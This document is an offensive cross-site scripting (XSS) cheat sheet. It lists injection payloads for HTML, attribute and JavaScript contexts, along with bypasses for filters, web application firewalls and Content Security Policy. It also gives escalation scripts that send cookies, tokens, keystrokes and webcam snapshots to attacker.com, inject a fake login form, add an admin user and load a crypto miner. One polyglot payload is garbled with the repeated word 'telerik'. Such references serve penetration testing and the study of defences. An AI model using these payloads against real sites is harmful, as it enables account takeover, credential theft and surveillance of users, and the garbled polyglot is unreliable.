# Cross-Site Scripting (XSS)

> Cross-Site Scripting (XSS) is a client-side code injection vulnerability that allows an attacker to execute malicious scripts in a victim's browser. XSS occurs when a web application includes untrusted data in its output without proper validation or encoding. This can lead to session hijacking, credential theft, defacement, malware distribution, and full account takeover.

## Summary

* [Tools](#tools)
* [Methodology](#methodology)
* [Reflected XSS](#reflected-xss)
* [Stored XSS](#stored-xss)
* [DOM-Based XSS](#dom-based-xss)
* [Blind XSS](#blind-xss)
* [XSS in HTML Context](#xss-in-html-context)
    * [Basic Payloads](#basic-payloads)
    * [Tag Injection](#tag-injection)
* [XSS in Attribute Context](#xss-in-attribute-context)
    * [Unquoted Attributes](#unquoted-attributes)
    * [Quoted Attributes](#quoted-attributes)
    * [Event Handler Attributes](#event-handler-attributes)
* [XSS in JavaScript Context](#xss-in-javascript-context)
    * [Inside String Variables](#inside-string-variables)
    * [Template Literals](#template-literals)
    * [Inside Script Blocks](#inside-script-blocks)
* [XSS via SVG and MathML](#xss-via-svg-and-mathml)
* [XSS via File Upload](#xss-via-file-upload)
* [XSS Filter Evasion](#xss-filter-evasion)
    * [Case Manipulation](#case-manipulation)
    * [Encoding Bypass](#encoding-bypass)
    * [Tag and Attribute Obfuscation](#tag-and-attribute-obfuscation)
    * [JavaScript Protocol Tricks](#javascript-protocol-tricks)
* [WAF Bypass Techniques](#waf-bypass-techniques)
* [CSP Bypass Techniques](#csp-bypass-techniques)
* [Event Handlers Reference](#event-handlers-reference)
* [XSS Polyglots](#xss-polyglots)
* [XSS to RCE Escalation](#xss-to-rce-escalation)
* [XSS Chaining and Impact Escalation](#xss-chaining-and-impact-escalation)
* [References](#references)

## Tools

| Tool | Description |
|------|-------------|
| [XSStrike](https://github.com/s0md3v/XSStrike) | Advanced XSS scanner with fuzzing and WAF detection |
| [Dalfox](https://github.com/hahwul/dalfox) | Fast parameter analysis and XSS scanning tool |
| [XSSer](https://github.com/epsylon/xsser) | Automated framework for detecting and exploiting XSS |
| [kxss](https://github.com/Emoe/kxss) | Filter URLs for reflected parameters |
| [Knoxss](https://knoxss.me) | Online XSS discovery service |
| [BruteXSS](https://github.com/rajeshmajumdar/BruteXSS) | Brute force XSS parameter discovery |
| [XSS Hunter](https://xsshunter.trufflesecurity.com/) | Blind XSS detection platform with screenshots |
| [ezXSS](https://github.com/ssl/ezXSS) | Self-hosted blind XSS platform |
| [DOM Invader](https://portswigger.net/burp/documentation/desktop/tools/dom-invader) | Burp Suite browser extension for DOM XSS testing |

## Methodology

1. Map all input vectors: URL parameters, form fields, headers (Referer, User-Agent), cookies, fragment identifiers, postMessage handlers
2. Test reflection: inject a unique canary string (e.g., `xss123test`) and search the response for it
3. Determine context: HTML body, attribute, JavaScript, URL, CSS, SVG, or JSON
4. Identify filters: check what characters/strings are blocked or encoded (`< > " ' / ( ) ; =`)
5. Craft context-appropriate payload
6. Test for DOM-based sinks: audit `document.write`, `innerHTML`, `eval`, `location`, `setTimeout`
7. Escalate: steal cookies, hijack sessions, pivot to CSRF, extract sensitive data

```ps1
# Quick reflection test with curl
curl -s "https://target.com/search?q=xss123test" | grep -i "xss123test"

# Dalfox automated scan
dalfox url "https://target.com/search?q=test" --blind https://your.xss.ht

# XSStrike scan
python3 xsstrike.py -u "https://target.com/search?q=test" --crawl -l 3

# Parameter discovery with Arjun + Dalfox
arjun -u "https://target.com/page" -oJ params.json
dalfox file params.json
```

## Reflected XSS

Reflected XSS occurs when user input is immediately returned in the server response without proper sanitization. The payload is typically delivered via a crafted URL.

```ps1
# Basic reflected XSS test
https://target.com/search?q=<script>alert(document.domain)</script>
https://target.com/search?q=<img src=x onerror=alert(1)>
https://target.com/error?msg=<svg/onload=alert(1)>

# Via HTTP headers reflected in error pages
curl -H "User-Agent: <script>alert(1)</script>" https://target.com/404
curl -H "Referer: <script>alert(1)</script>" https://target.com/page
```

## Stored XSS

Stored XSS occurs when the payload is permanently saved on the target server (database, message forum, comment field, log) and served to other users.

```ps1
# Common injection points
# - User profile fields (name, bio, website)
# - Comments and reviews
# - Forum posts and messages
# - File names and metadata
# - Support tickets
# - Chat messages (WebSocket/STOMP)
# - Email subjects

# Payload in profile name
"><img src=x onerror=fetch('https://attacker.com/steal?c='+document.cookie)>

# Payload in markdown-supporting fields
[Click me](javascript:alert(document.domain))
![img](x" onerror="alert(1))
```

## DOM-Based XSS

DOM-based XSS occurs when client-side JavaScript processes user input (sources) and passes it to a dangerous function (sink) without sanitization. The payload never reaches the server.

**Common Sources:**

| Source | Description |
|--------|-------------|
| `document.URL` | Full URL of the current page |
| `document.documentURI` | URI of the document |
| `document.location` | Location object (href, search, hash) |
| `location.hash` | Fragment identifier after # |
| `location.search` | Query string after ? |
| `document.referrer` | Referring page URL |
| `window.name` | Window name (persists across navigations) |
| `postMessage` | Cross-origin messaging data |
| `localStorage` / `sessionStorage` | Web storage values |

**Common Sinks:**

| Sink | Risk Level |
|------|------------|
| `document.write()` | Critical |
| `element.innerHTML` | Critical |
| `element.outerHTML` | Critical |
| `eval()` | Critical |
| `setTimeout(string)` | Critical |
| `setInterval(string)` | Critical |
| `Function(string)` | Critical |
| `location.href` | High |
| `location.assign()` | High |
| `jQuery.html()` | Critical |
| `$.append()` | High |
| `element.insertAdjacentHTML()` | Critical |
| `document.writeln()` | Critical |

```html
<!-- DOM XSS via location.hash -->
<script>
  var x = location.hash.substring(1);
  document.getElementById("output").innerHTML = x;
</script>
<!-- Trigger: https://target.com/page#<img src=x onerror=alert(1)> -->

<!-- DOM XSS via document.write -->
<script>
  var query = new URLSearchParams(window.location.search);
  document.write("<h1>Results for: " + query.get("q") + "</h1>");
</script>
<!-- Trigger: https://target.com/search?q=</h1><script>alert(1)</script> -->

<!-- DOM XSS via postMessage -->
<script>
  window.addEventListener("message", function(e) {
    document.getElementById("msg").innerHTML = e.data;
  });
</script>
<!-- Exploit from attacker page -->
<script>
  targetWindow.postMessage("<img src=x onerror=alert(document.domain)>", "*");
</script>

<!-- DOM XSS via window.name -->
<!-- Step 1: Set window.name on attacker page -->
<script>
  window.name = "<img src=x onerror=alert(document.domain)>";
  window.location = "https://target.com/vulnerable";
</script>
```

## Blind XSS

Blind XSS fires in a context the attacker cannot directly observe, such as admin panels, logging dashboards, support ticket systems, or email clients.

```html
<!-- Blind XSS payloads - fire when viewed by admin/support -->
"><script src=https://your.xss.ht/probe></script>
"><img src=x onerror="var s=document.createElement('script');s.src='https://your.xss.ht/probe';document.head.appendChild(s)">
'"><svg/onload="fetch('https://attacker.com/collect?'+btoa(document.cookie+'\n'+document.location+'\n'+document.body.innerHTML.substring(0,500)))">

<!-- Inject into User-Agent header (logged by admin panels) -->
User-Agent: <script src=https://your.xss.ht/probe></script>

<!-- Inject into support ticket / contact form -->
Name: "><script src=https://your.xss.ht/probe></script>
Subject: <img src=x onerror=fetch('https://your.xss.ht/probe')>
```

## XSS in HTML Context

### Basic Payloads

```html
<script>alert(document.domain)</script>
<script>alert(String.fromCharCode(88,83,83))</script>
<script src=https://attacker.com/evil.js></script>
<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>
```

### Tag Injection

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<input onfocus=alert(1) autofocus>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>
<meter onmouseover=alert(1)>0</meter>
<keygen onfocus=alert(1) autofocus>
<isindex action=javascript:alert(1) type=image>
<embed src="data:text/html,<script>alert(1)</script>">
<object data="data:text/html,<script>alert(1)</script>">
<iframe src="javascript:alert(1)">
<iframe srcdoc="<script>alert(1)</script>">
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
```

## XSS in Attribute Context

### Unquoted Attributes

```html
<!-- When reflected inside an unquoted attribute -->
<input type=text value=INJECTION>

<!-- Break out with space + event handler -->
x onfocus=alert(1) autofocus
x onmouseover=alert(1)

<!-- Result: <input type=text value=x onfocus=alert(1) autofocus> -->
```

### Quoted Attributes

```html
<!-- When reflected inside a quoted attribute -->
<input type="text" value="INJECTION">

<!-- Break out of quotes -->
"><script>alert(1)</script>
" onfocus="alert(1)" autofocus="
" onmouseover="alert(1)" x="
"><img src=x onerror=alert(1)>

<!-- Inside href/src/action attributes -->
<a href="javascript:alert(1)">click</a>
<a href="data:text/html,<script>alert(1)</script>">click</a>
<form action="javascript:alert(1)"><button>submit</button></form>
```

### Event Handler Attributes

```html
<!-- When reflected inside an event handler -->
<button onclick="doSomething('INJECTION')">

<!-- Break out of string inside event handler -->
');alert(1);//
')};alert(1);//
');alert(1);('
```

## XSS in JavaScript Context

### Inside String Variables

```ps1
# When reflected inside a JS string variable
# var name = 'INJECTION';
'-alert(1)-'
';alert(1);//
\';alert(1);//
</script><script>alert(1)</script>

# When reflected inside double-quoted string
# var name = "INJECTION";
"-alert(1)-"
";alert(1);//
\";alert(1);//
</script><script>alert(1)</script>
```

### Template Literals

```ps1
# When reflected inside template literals (backticks)
# var name = `Hello INJECTION`;
${alert(1)}
${constructor.constructor('alert(1)')()}
${this.constructor.constructor('alert(1)')()}
```

### Inside Script Blocks

```html
<!-- When reflected in a script block -->
<script>
  var data = {"name": "INJECTION"};
</script>

<!-- Payloads -->
</script><script>alert(1)</script>
";alert(1);//
"};alert(1);{"x":"

<!-- Inside JSON.parse or inline JSON -->
</script><img src=x onerror=alert(1)>
```

## XSS via SVG and MathML

SVG and MathML elements exist in separate XML namespaces and can bypass HTML sanitizers.

```html
<!-- SVG-based XSS -->
<svg/onload=alert(1)>
<svg><script>alert(1)</script></svg>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><set onbegin=alert(1) attributename=x to=1>
<svg><a xlink:href="javascript:alert(1)"><text y="1em">click</text></a></svg>
<svg><foreignObject><body onload=alert(1)></foreignObject></svg>
<svg><use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>#x">

<!-- MathML-based XSS -->
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
<math><mi><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
<math><mtext><img src=x onerror=alert(1)></mtext></math>

<!-- SVG file upload XSS -->
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <text x="10" y="20">XSS via SVG upload</text>
</svg>
```

## XSS via File Upload

```ps1
# SVG file with embedded JavaScript
# Save as payload.svg
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <script>alert(document.domain)</script>
</svg>

# HTML file disguised as image
# Content-Type confusion
GIF89a<script>alert(1)</script>

# XSS via filename
"><img src=x onerror=alert(1)>.png

# XSS in EXIF metadata
exiftool -Comment='"><script>alert(1)</script>' image.jpg

# PDF XSS (if viewed inline)
%PDF-1.4
1 0 obj<</Pages 2 0 R>>endobj
2 0 obj<</Kids[3 0 R]/Count 1>>endobj
3 0 obj<</AA<</O<</S/JavaScript/JS(app.alert(1))>>>>/MediaBox[0 0 612 792]>>endobj
```

## XSS Filter Evasion

### Case Manipulation

```html
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x ONERROR=alert(1)>
<iMg SrC=x OnErRoR=alert(1)>
<BODY ONLOAD=alert(1)>
```

### Encoding Bypass

```html
<!-- HTML entity encoding -->
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>
<img src=x onerror=&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>

<!-- URL encoding in href -->
<a href="javascript:%61%6c%65%72%74%28%31%29">click</a>

<!-- Unicode escapes in JavaScript context -->
<script>alert(1)</script>
<script>eval('\x61\x6c\x65\x72\x74\x28\x31\x29')</script>

<!-- Double encoding -->
%253Cscript%253Ealert(1)%253C%252Fscript%253E

<!-- Base64 in data URI -->
<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">click</a>
<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">

<!-- Decimal/octal/hex IP in src -->
<script src="http://0x7f000001/evil.js"></script>
```

### Tag and Attribute Obfuscation

```html
<!-- Null bytes -->
<scri%00pt>alert(1)</scri%00pt>
<img src=x o%00nerror=alert(1)>

<!-- Tab, newline, carriage return inside tag -->
<img/src=x	onerror=alert(1)>
<img/src=x
onerror=alert(1)>
<img/src=x&#13;onerror=alert(1)>
<img/src=x&#10;onerror=alert(1)>
<img/src=x&#9;onerror=alert(1)>

<!-- Forward slash instead of space -->
<svg/onload=alert(1)>
<img/src=x/onerror=alert(1)>

<!-- Backtick instead of quotes (IE) -->
<img src=x onerror=`alert(1)`>

<!-- Closing tag bypass -->
<script>alert(1)</script
<script>alert(1)//
```

### JavaScript Protocol Tricks

```html
<!-- Case and whitespace in javascript: -->
<a href="JaVaScRiPt:alert(1)">click</a>
<a href="  javascript:alert(1)">click</a>
<a href="javascript&#58;alert(1)">click</a>
<a href="&#106;avascript:alert(1)">click</a>
<a href="&#74;&#65;&#86;&#65;&#83;&#67;&#82;&#73;&#80;&#84;&#58;alert(1)">click</a>

<!-- Tab/newline within javascript: -->
<a href="java	script:alert(1)">click</a>
<a href="java&#x0a;script:alert(1)">click</a>
<a href="java&#x0d;script:alert(1)">click</a>

<!-- Using String.fromCharCode -->
<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>

<!-- Constructor chain -->
<img src=x onerror="this.constructor.constructor('alert(1)')()">

<!-- atob() -->
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>

<!-- Top/self/parent/frames -->
<img src=x onerror=top['al'+'ert'](1)>
<img src=x onerror=self['al'+'ert'](1)>
<img src=x onerror=window['al\x65rt'](1)>
```

## WAF Bypass Techniques

```html
<!-- Cloudflare bypass patterns -->
<svg onload=alert&#40;1&#41;>
<a href="j%0Aavascript:alert(1)">
<details/open/ontoggle=self[`\x61lert`]`1`>

<!-- Akamai bypass patterns -->
<d3v/onauxclick=[2].some(confirm)>
<details/open/ontoggle=confirm(1)>

<!-- Imperva/Incapsula bypass -->
<img src=x onerror=prompt(1)>
<svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>

<!-- ModSecurity CRS bypass -->
<img src=x onerror="a]|alert(1)|">
<a href="javas%09cript:alert(1)">

<!-- General WAF bypass strategies -->
<!-- 1. Unusual tags that WAFs don't filter -->
<details open ontoggle=alert(1)>
<meter onmouseover=alert(1)>0</meter>
<marquee onstart=alert(1)>

<!-- 2. Event handler chaining -->
<svg><animate onbegin=alert(1) attributeName=x dur=1s>

<!-- 3. Breaking up keywords -->
<img src=x onerror=window['al'+'ert'](1)>
<img src=x onerror=self['\x61lert'](1)>

<!-- 4. Using constructor -->
<img src=x onerror="[].constructor.constructor('alert(1)')()">

<!-- 5. Comment insertion -->
<script>al/**/ert(1)</script>
<!--><svg/onload=alert(1)>

<!-- 6. Double encoding -->
%253Csvg%2520onload%253Dalert(1)%253E

<!-- 7. Mutation-based (mXSS via innerHTML parsing) -->
<listing><img src=1 onerror=alert(1)></listing>
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
```

## CSP Bypass Techniques

```ps1
# Identify CSP headers
curl -sI https://target.com | grep -i content-security-policy

# Common CSP bypass strategies:

# 1. JSONP endpoints on whitelisted domains
"><script src="https://whitelisted.cdn.com/jsonp?callback=alert(1)//"></script>

# 2. AngularJS on whitelisted CDN (if angular.js is allowed)
<div ng-app ng-csp><div ng-click="$event.view.alert(1)">click</div></div>
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.js"></script>{{constructor.constructor('alert(1)')()}}

# 3. base-uri not set — inject <base> to hijack relative script paths
<base href="https://attacker.com/">
# Scripts loading "./app.js" will now fetch from attacker.com/app.js

# 4. Dangling markup injection (exfiltrate with CSP)
<img src="https://attacker.com/steal?data=
# If page content follows, it becomes part of the URL

# 5. script-src 'unsafe-eval' — eval/setTimeout/Function available
<img src=x onerror="eval('alert(1)')">

# 6. script-src with 'self' — upload a JS file
# Upload a .js file (or SVG with script) to same origin, then reference it

# 7. object-src not restricted
<object data="data:text/html,<script>alert(1)</script>">

# 8. CSP via meta tag can be overridden
# If CSP is set via <meta> tag only (no header), inject before it:
<meta http-equiv="Content-Security-Policy" content="script-src 'unsafe-inline'">

# 9. style-src with CSS injection for data exfiltration
<style>input[value^="a"]{background:url(https://attacker.com/a)}</style>

# 10. Nonce reuse / static nonce
<script nonce="KNOWN_STATIC_NONCE">alert(1)</script>
```

## Event Handlers Reference

Comprehensive list of event handlers for XSS payload delivery:

| Event Handler | Trigger | Example |
|--------------|---------|---------|
| `onload` | Element loads | `<body onload=alert(1)>` |
| `onerror` | Error loading resource | `<img src=x onerror=alert(1)>` |
| `onfocus` | Element receives focus | `<input onfocus=alert(1) autofocus>` |
| `onblur` | Element loses focus | `<input onblur=alert(1) autofocus>` |
| `onclick` | Element is clicked | `<div onclick=alert(1)>click</div>` |
| `ondblclick` | Double click | `<div ondblclick=alert(1)>dblclick</div>` |
| `onmouseover` | Mouse enters element | `<div onmouseover=alert(1)>hover</div>` |
| `onmouseout` | Mouse leaves element | `<div onmouseout=alert(1)>leave</div>` |
| `onmousemove` | Mouse moves over element | `<div onmousemove=alert(1)>move</div>` |
| `onmouseenter` | Mouse enters (no bubble) | `<div onmouseenter=alert(1)>enter</div>` |
| `onkeydown` | Key pressed | `<input onkeydown=alert(1)>` |
| `onkeyup` | Key released | `<input onkeyup=alert(1)>` |
| `onkeypress` | Key pressed (deprecated) | `<input onkeypress=alert(1)>` |
| `onchange` | Value changed | `<select onchange=alert(1)><option>1</option></select>` |
| `oninput` | Input value changes | `<input oninput=alert(1)>` |
| `onsubmit` | Form submitted | `<form onsubmit=alert(1)><button>go</button></form>` |
| `onreset` | Form reset | `<form onreset=alert(1)><button type=reset>x</button></form>` |
| `ontoggle` | Details toggled | `<details open ontoggle=alert(1)>` |
| `onstart` | Marquee starts | `<marquee onstart=alert(1)>` |
| `onfinish` | Marquee finishes | `<marquee onfinish=alert(1) loop=1>x</marquee>` |
| `onbegin` | SVG animation begins | `<svg><animate onbegin=alert(1) attributeName=x>` |
| `onanimationend` | CSS animation ends | Requires CSS @keyframes |
| `ontransitionend` | CSS transition ends | Requires CSS transition |
| `onhashchange` | URL hash changes | `<body onhashchange=alert(1)>` |
| `onpopstate` | History state pops | `<body onpopstate=alert(1)>` |
| `onresize` | Window resized | `<body onresize=alert(1)>` |
| `onscroll` | Element scrolled | `<body onscroll=alert(1)>` |
| `onwheel` | Mouse wheel | `<div onwheel=alert(1)>scroll</div>` |
| `oncopy` | Content copied | `<div oncopy=alert(1)>copy me</div>` |
| `oncut` | Content cut | `<input oncut=alert(1) value="cut me">` |
| `onpaste` | Content pasted | `<input onpaste=alert(1)>` |
| `ondrag` | Element dragged | `<div draggable=true ondrag=alert(1)>drag</div>` |
| `ondrop` | Element dropped | `<div ondrop=alert(1)>drop zone</div>` |
| `oncontextmenu` | Right click | `<div oncontextmenu=alert(1)>right-click</div>` |
| `onauxclick` | Non-primary click | `<div onauxclick=alert(1)>middle-click</div>` |
| `onpointerover` | Pointer enters | `<div onpointerover=alert(1)>hover</div>` |

## XSS Polyglots

Polyglot payloads work across multiple contexts (HTML, attribute, JS string):

```html
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0telerik%0telerik8telerik5telerik//telerik\x3telerikcsv:telerikxtelerikmtelerikrtelerik/**telerik%0A*/(1)/*</telerik*/telerik'>'>*/<telerikscript>/*<teleriksvg/*/teleriksc>*/teleriksc ript>telerikonfocus=alert(1)>*/telerik//-->

'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\></|\><plaintext/onmouseover=prompt(1)><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->"></script><script>alert(1)</script>"><img/id="confirm&lpar;1)"/alt="/"src="/"onerror=eval(id&%23x29;>'"><img src="https:attacker.com/1">

<!-- Compact polyglot -->
';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//--></SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>

<!-- Modern concise polyglot -->
"><svg/onload=alert(1)>'><svg/onload=alert(1)>`;alert(1)//

<!-- Context-breaker polyglot -->
</script><svg onload=alert(1)>
```

## XSS to RCE Escalation

```html
<!-- 1. XSS to admin account takeover → RCE via admin functionality -->
<script>
  fetch('/admin/api/execute', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({command: 'id; whoami; cat /etc/passwd'})
  }).then(r=>r.text()).then(d=>fetch('https://attacker.com/exfil?d='+btoa(d)));
</script>

<!-- 2. XSS + Electron/CEF → nodeIntegration RCE -->
<script>
  require('child_process').exec('calc.exe');
</script>

<!-- 3. XSS → Service Worker registration for persistence -->
<script>
  navigator.serviceWorker.register('/sw.js');
</script>

<!-- 4. XSS in PDF viewer (Chromium) -->
<!-- CVE-dependent, check Chromium PDF JS API -->

<!-- 5. XSS → CSRF to change admin password / add admin user -->
<script>
  fetch('/admin/users', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({username:'pwned', password:'pwned123', role:'admin'})
  });
</script>
```

## XSS Chaining and Impact Escalation

```html
<!-- Cookie theft -->
<script>
  new Image().src='https://attacker.com/steal?c='+encodeURIComponent(document.cookie);
</script>

<!-- Session token from localStorage -->
<script>
  fetch('https://attacker.com/steal?t='+encodeURIComponent(localStorage.getItem('token')));
</script>

<!-- Keylogger -->
<script>
  document.onkeypress=function(e){
    new Image().src='https://attacker.com/keys?k='+e.key;
  }
</script>

<!-- Phishing - inject fake login form -->
<script>
  document.body.innerHTML='<h2>Session expired. Please log in again.</h2><form action="https://attacker.com/phish" method="POST"><input name="user" placeholder="Username"><input name="pass" type="password" placeholder="Password"><button>Login</button></form>';
</script>

<!-- Webcam/microphone capture (requires HTTPS + user grant) -->
<script>
  navigator.mediaDevices.getUserMedia({video:true}).then(s=>{
    var v=document.createElement('video');
    v.srcObject=s;v.play();
    setTimeout(()=>{
      var c=document.createElement('canvas');
      c.getContext('2d').drawImage(v,0,0);
      fetch('https://attacker.com/snap',{method:'POST',body:c.toDataURL()});
    },3000);
  });
</script>

<!-- Port scanning internal network via XSS -->
<script>
  for(var i=1;i<=255;i++){
    var img=new Image();
    img.src='http://192.168.1.'+i+':8080/';
    img.onload=function(){fetch('https://attacker.com/alive?ip='+this.src)};
  }
</script>

<!-- Cryptocurrency miner injection -->
<script src="https://attacker.com/miner.js"></script>
```

## References

* [PortSwigger - Cross-Site Scripting](https://portswigger.net/web-security/cross-site-scripting)
* [OWASP - XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Scripting_Prevention_Cheat_Sheet.html)
* [PayloadsAllTheThings - XSS Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
* [HackTricks - XSS](https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting)
* [HTML5 Security Cheatsheet](https://html5sec.org/)
* [XSS Filter Evasion - OWASP](https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html)
* [CSP Evaluator](https://csp-evaluator.withgoogle.com/)
* [Cure53 mXSS Paper](https://cure53.de/fp170.pdf)
